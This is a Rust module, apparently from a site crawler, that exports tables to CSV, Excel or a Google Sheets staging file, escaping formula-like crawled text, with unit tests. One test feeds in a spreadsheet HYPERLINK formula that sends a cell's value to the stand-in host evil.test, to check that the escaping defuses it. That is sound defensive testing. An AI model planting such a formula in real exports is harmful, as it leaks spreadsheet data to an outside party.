//! Writes tables, row by row: a CSV file, an Excel workbook, or a sheet of a workbook that holds several.

use std::cell::RefCell;
use std::fs::File;
use std::io::{Error, ErrorKind, Read, Result, Write};
use std::path::{Path, PathBuf};

use rust_xlsxwriter::{Format as CellFormat, Workbook, Worksheet, XlsxError};
use serde::{Deserialize, Serialize};

use crate::session::replace_file;

/// What kind of file a table goes to.
#[derive(Clone, Copy, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum Format {
    #[default]
    Csv,
    Xlsx,
    /// Spreadsheets in the person's Google Drive, for Multi-Export only.
    Sheets,
}

impl Format {
    pub const ALL: [Format; 3] = [Format::Csv, Format::Xlsx, Format::Sheets];
    /// Those that make files.
    pub const FILES: [Format; 2] = [Format::Csv, Format::Xlsx];

    pub fn extension(self) -> &'static str {
        match self {
            Format::Csv => "csv",
            Format::Xlsx => "xlsx",
            // Only the file it waits in has one.
            Format::Sheets => "sheet",
        }
    }

    /// Its name (in English, for `tr`).
    pub fn label(self) -> &'static str {
        match self {
            Format::Csv => "CSV",
            Format::Xlsx => "Excel (.xlsx)",
            Format::Sheets => "Google Sheets",
        }
    }

    /// By the file's ending; CSV for any other.
    pub fn of(path: &Path) -> Format {
        Format::ALL.into_iter().find(|f| path.extension().is_some_and(|e| e.eq_ignore_ascii_case(f.extension()))).unwrap_or_default()
    }
}

/// Where an export goes.
#[derive(Clone, Copy)]
pub(crate) struct Dest<'a> {
    /// The file, or the folder of an export that writes several. For a sheet of `book`, only its name counts.
    pub path: &'a Path,
    pub format: Format,
    /// The workbook that takes every table instead of a file of its own.
    pub book: Option<&'a RefCell<Book>>,
    /// Adds the rows to those a CSV file has, each with this first: when its crawl started.
    pub add: Option<&'a str>,
}

impl<'a> Dest<'a> {
    /// A file, in the format its ending says.
    pub fn file(path: &'a Path) -> Dest<'a> {
        Dest { path, format: Format::of(path), book: None, add: None }
    }

    /// The path of the table `name` in this folder.
    pub fn table(&self, name: &str) -> PathBuf {
        self.path.join(format!("{name}.{}", self.format.extension()))
    }
}

/// The byte order mark that opens every CSV file, so Excel reads the UTF-8 text as UTF-8 and not as the local code page.
pub(crate) const BOM: &[u8] = b"\xEF\xBB\xBF";

/// Writes `headers` (none when empty) and the rows, which are made one at a time, so a long export needn't fit in
/// memory; returns how many rows.
pub(crate) fn write<H: AsRef<str>, R: AsRef<[String]>>(to: Dest<'_>, headers: &[H], rows: impl Iterator<Item = R>) -> Result<usize> {
    let name = to.path.file_stem().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    match (to.book, to.format) {
        (Some(book), _) => book.borrow_mut().add(&name, headers, rows),
        (None, Format::Xlsx) => {
            let mut book = Book::new(false);
            let n = book.add(&name, headers, rows)?;
            book.save(to.path)?;
            Ok(n)
        }
        // One line of JSON for the headings and one for each row; `google_sheets` sends them.
        (None, Format::Sheets) => replace_file(to.path, |f| {
            let headers: Vec<&str> = headers.iter().map(AsRef::as_ref).collect();
            writeln!(f, "{}", serde_json::to_string(&headers)?)?;
            let mut n = 0;
            for r in rows {
                writeln!(f, "{}", serde_json::to_string(r.as_ref())?)?;
                n += 1;
            }
            Ok(n)
        }),
        (None, Format::Csv) if let Some(start) = to.add => add(to.path, start, headers, rows),
        (None, Format::Csv) => replace_file(to.path, |f| {
            f.write_all(BOM)?;
            if !headers.is_empty() {
                writeln!(f, "{}", line(headers))?;
            }
            let mut n = 0;
            for r in rows {
                writeln!(f, "{}", line(r.as_ref()))?;
                n += 1;
            }
            Ok(n)
        }),
    }
}

/// The column that says which crawl a row came from, in a file several crawls add to.
pub(crate) const START: &str = "Crawl Start Timestamp";

/// Writes the rows under those the file at `path` has. Its columns must be the same, or they would no longer line up.
fn add<H: AsRef<str>, R: AsRef<[String]>>(path: &Path, start: &str, headers: &[H], rows: impl Iterator<Item = R>) -> Result<usize> {
    let mut head = BOM.to_vec();
    if !headers.is_empty() {
        writeln!(head, "{START},{}", line(headers))?;
    }
    let mut old = match File::open(path) {
        Ok(f) if f.metadata()?.len() > 0 => Some(f),
        Ok(_) => None,
        Err(e) if e.kind() == ErrorKind::NotFound => None,
        Err(e) => return Err(e),
    };
    if let Some(f) = &mut old {
        let mut has = Vec::new();
        f.take(head.len() as u64).read_to_end(&mut has)?;
        if has != head {
            return Err(Error::other("its columns aren't those of this export, so nothing was added. Move the file away to start a new one"));
        }
    }
    replace_file(path, |f| {
        f.write_all(&head)?;
        if let Some(old) = &mut old {
            std::io::copy(old, f)?;
        }
        let mut n = 0;
        for r in rows {
            writeln!(f, "{},{}", field(start), line(r.as_ref()))?;
            n += 1;
        }
        Ok(n)
    })
}

fn line<S: AsRef<str>>(cells: &[S]) -> String {
    cells.iter().map(|c| field(c.as_ref())).collect::<Vec<_>>().join(",")
}

/// A cell of a CSV line. Crawled text that a spreadsheet would run as a formula gets a `'` before it.
fn field(s: &str) -> String {
    let mark = if is_formula(s) { "'" } else { "" };
    if s.contains([',', '"', '\n', '\r']) { format!("\"{mark}{}\"", s.replace('"', "\"\"")) } else { format!("{mark}{s}") }
}

/// Whether a spreadsheet would take `s` for a formula. A number with a sign isn't one.
fn is_formula(s: &str) -> bool {
    s.starts_with(['=', '+', '-', '@', '\t', '\r']) && s.len() > 1 && s.parse::<f64>().is_err()
}

/// What an Excel sheet and its cells can hold.
const MOST_ROWS: u32 = 1_048_576;
const MOST_COLUMNS: usize = 16_384;
const LONGEST_TEXT: usize = 32_767;
const LONGEST_NAME: usize = 31;

/// An Excel workbook being filled. Its rows wait in a temporary file, not in memory.
pub(crate) struct Book {
    workbook: Workbook,
    sheets: usize,
    most_rows: u32,
    /// Makes no sheet for a table without a row.
    skip_empty: bool,
}

impl Book {
    pub fn new(skip_empty: bool) -> Book {
        Book { workbook: Workbook::new(), sheets: 0, most_rows: MOST_ROWS, skip_empty }
    }

    /// Adds a table; one longer than a sheet goes on in another, under the same headings.
    fn add<H: AsRef<str>, R: AsRef<[String]>>(&mut self, name: &str, headers: &[H], rows: impl Iterator<Item = R>) -> Result<usize> {
        let mut rows = rows.peekable();
        if self.skip_empty && rows.peek().is_none() {
            return Ok(0);
        }
        let percent = CellFormat::new().set_num_format("0.00%");
        let mut n = 0;
        loop {
            self.sheets += 1;
            let sheet = self.workbook.add_worksheet_with_constant_memory().map_err(Error::other)?;
            sheet.set_name(sheet_name(self.sheets, name, LONGEST_NAME)).map_err(Error::other)?;
            let mut at = 0;
            if !headers.is_empty() {
                fill(sheet, at, headers, &percent)?;
                at += 1;
            }
            while at < self.most_rows
                && let Some(row) = rows.next()
            {
                fill(sheet, at, row.as_ref(), &percent)?;
                (at, n) = (at + 1, n + 1);
            }
            if rows.peek().is_none() {
                return Ok(n);
            }
        }
    }

    /// Writes the workbook, unless nothing was added; Excel can't open one without a sheet.
    pub fn save(&mut self, path: &Path) -> Result<()> {
        if self.sheets == 0 {
            return Ok(());
        }
        replace_file(path, |f| self.workbook.save_to_writer(f).map_err(Error::other))
    }
}

/// A sheet's name: numbered, as no two may be the same, without what Excel refuses, and of `longest` characters at most.
pub(crate) fn sheet_name(number: usize, name: &str, longest: usize) -> String {
    let safe = name.chars().map(|c| if c.is_control() || "[]:*?/\\'".contains(c) { '_' } else { c });
    format!("{number} - ").chars().chain(safe).take(longest).collect()
}

fn fill<S: AsRef<str>>(sheet: &mut Worksheet, row: u32, cells: &[S], percent: &CellFormat) -> Result<()> {
    if cells.len() > MOST_COLUMNS {
        return Err(Error::other(format!("An Excel sheet can't hold {} columns: choose CSV", cells.len())));
    }
    for (column, cell) in (0u16..).zip(cells) {
        put(sheet, row, column, cell.as_ref(), percent).map_err(Error::other)?;
    }
    Ok(())
}

/// Numbers and percentages become numbers, to sort and add up. Text is never a formula here.
fn put(sheet: &mut Worksheet, row: u32, column: u16, cell: &str, percent: &CellFormat) -> std::result::Result<(), XlsxError> {
    if cell.trim().is_empty() {
        return Ok(());
    }
    if let Some(n) = number(cell) {
        sheet.write_number(row, column, n)?;
    } else if let Some(n) = cell.strip_suffix('%').and_then(number) {
        sheet.write_number_with_format(row, column, n / 100.0, percent)?;
    } else if cell.encode_utf16().count() > LONGEST_TEXT {
        sheet.write_string(row, column, "Too long for an Excel cell: choose CSV")?;
    } else {
        sheet.write_string(row, column, cell)?;
    }
    Ok(())
}

/// A plain number that reads the same as a number: no zeros in front, no exponent, and not more digits than Excel keeps.
pub(crate) fn number(s: &str) -> Option<f64> {
    let digits = s.strip_prefix('-').unwrap_or(s);
    let (whole, part) = digits.split_once('.').unwrap_or((digits, "0"));
    let plain = |d: &str| !d.is_empty() && d.bytes().all(|b| b.is_ascii_digit());
    let good = plain(whole) && plain(part) && (whole == "0" || !whole.starts_with('0')) && whole.len() + part.len() <= 15;
    good.then(|| s.parse().ok()).flatten()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_crawled_text_is_never_a_formula() {
        assert_eq!(field("=1+1"), "'=1+1");
        assert_eq!(field("=HYPERLINK(\"https://evil.test/?\"&A1,\"open\")"), "\"'=HYPERLINK(\"\"https://evil.test/?\"\"&A1,\"\"open\"\")\"");
        for s in ["@SUM(A1)", "+1+1", "-1+1", "\t=1", "\r=1"] {
            assert!(field(s).trim_start_matches('"').starts_with('\''), "{s:?}");
        }
        for s in ["-5", "+0.25", "-", "https://a.test/?a=1", "a=b", ""] {
            assert_eq!(field(s), s);
        }
    }

    #[test]
    fn only_plain_numbers_become_numbers() {
        for (s, n) in [("0", 0.0), ("200", 200.0), ("-5", -5.0), ("0.25", 0.25), ("123456789012.5", 123_456_789_012.5)] {
            assert_eq!(number(s), Some(n), "{s}");
        }
        for s in ["", "-", ".5", "5.", "007", "1e5", "+1", "NaN", "inf", "1,5", "1 000", "12345678901234567890", "2026-12-21", "١"] {
            assert_eq!(number(s), None, "{s}");
        }
    }

    /// The files of a workbook, by name.
    fn unpack(path: &Path) -> std::collections::BTreeMap<String, String> {
        let mut zip = zip::ZipArchive::new(std::fs::File::open(path).expect("open")).expect("a zip");
        let names: Vec<String> = zip.file_names().map(|n| n.expect("a name").into_owned()).collect();
        names.into_iter().map(|n| (n.clone(), std::io::read_to_string(zip.by_name(&n).expect("a file")).expect("text"))).collect()
    }

    fn rows(cells: &[&[&str]]) -> Vec<Vec<String>> {
        cells.iter().map(|r| r.iter().map(|c| c.to_string()).collect()).collect()
    }

    #[test]
    fn a_csv_file_opens_with_a_byte_order_mark_so_spreadsheets_read_it_as_utf8() {
        let dir = crate::private_temp::folder("sheet").expect("folder");
        let path = dir.join("a.csv");
        assert_eq!(write(Dest::file(&path), &["Title"], rows(&[&["Şehir rehberi"]]).iter()).expect("write"), 1);
        let bytes = std::fs::read(&path).expect("read");
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(bytes, [BOM, "Title\nŞehir rehberi\n".as_bytes()].concat());
    }

    #[test]
    fn a_workbook_holds_numbers_as_numbers_and_text_as_text() {
        let dir = crate::private_temp::folder("sheet").expect("folder");
        let path = dir.join("internal_all.XLSX");
        let long = "x".repeat(LONGEST_TEXT + 1);
        let table = rows(&[&["=1+1", "200", "12.5%", ""], &["Ş & <b>", "007", "%", &long]]);
        assert_eq!(write(Dest::file(&path), &["Title", "Status Code", "Share", "Text"], table.iter()).expect("write"), 2);
        let files = unpack(&path);
        let _ = std::fs::remove_dir_all(&dir);
        assert!(files["xl/workbook.xml"].contains("name=\"1 - internal_all\""));
        let sheet = &files["xl/worksheets/sheet1.xml"];
        assert!(sheet.contains("<c r=\"B2\"><v>200</v></c>") && sheet.contains("<v>0.125</v>"), "{sheet}");
        assert!(!sheet.contains("<f>") && !sheet.contains("r=\"D2\"") && !sheet.contains("xxx"), "{sheet}");
        for text in [">=1+1<", ">Ş &amp; &lt;b&gt;<", ">007<", ">%<", "choose CSV"] {
            assert!(sheet.contains(text), "{text}: {sheet}");
        }
    }

    #[test]
    fn a_table_longer_than_a_sheet_goes_on_in_another_under_the_same_headings() {
        let dir = crate::private_temp::folder("sheet").expect("folder");
        let path = dir.join("book.xlsx");
        let mut book = Book { most_rows: 3, ..Book::new(true) };
        assert_eq!(book.add("a", &["N"], rows(&[&["1"], &["2"], &["3"], &["4"], &["5"]]).iter()).expect("add"), 5);
        assert_eq!(book.add("full", &["N"], rows(&[&["6"], &["7"]]).iter()).expect("add"), 2);
        assert_eq!(book.add("empty", &["N"], rows(&[]).iter()).expect("add"), 0);
        book.save(&path).expect("save");
        let files = unpack(&path);
        let _ = std::fs::remove_dir_all(&dir);
        let names: Vec<&str> = files["xl/workbook.xml"].split("<sheet name=\"").skip(1).filter_map(|s| s.split('"').next()).collect();
        assert_eq!(names, ["1 - a", "2 - a", "3 - a", "4 - full"]);
        let values = |n: usize| files[&format!("xl/worksheets/sheet{n}.xml")].matches("<v>").count();
        let headed = |n: usize| files[&format!("xl/worksheets/sheet{n}.xml")].contains(">N<");
        assert_eq!([1, 2, 3, 4].map(values), [2, 2, 1, 2]);
        assert!((1..=4).all(headed));
    }

    #[test]
    fn a_table_too_wide_for_a_sheet_says_so_and_leaves_no_file() {
        let dir = crate::private_temp::folder("sheet").expect("folder");
        let path = dir.join("wide.xlsx");
        let wide = [vec!["1".to_string(); MOST_COLUMNS + 1]];
        assert!(write::<&str, _>(Dest::file(&path), &[], wide.iter()).is_err_and(|e| e.to_string().contains("CSV")));
        assert_eq!(std::fs::read_dir(&dir).expect("list").count(), 0);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn sheet_names_are_ones_excel_takes() {
        assert_eq!(sheet_name(1, "internal_all", LONGEST_NAME), "1 - internal_all");
        assert_eq!(sheet_name(2, "a/b:c'", LONGEST_NAME), "2 - a_b_c_");
        assert_eq!(sheet_name(12, &"ş".repeat(60), LONGEST_NAME).chars().count(), LONGEST_NAME);
    }
}
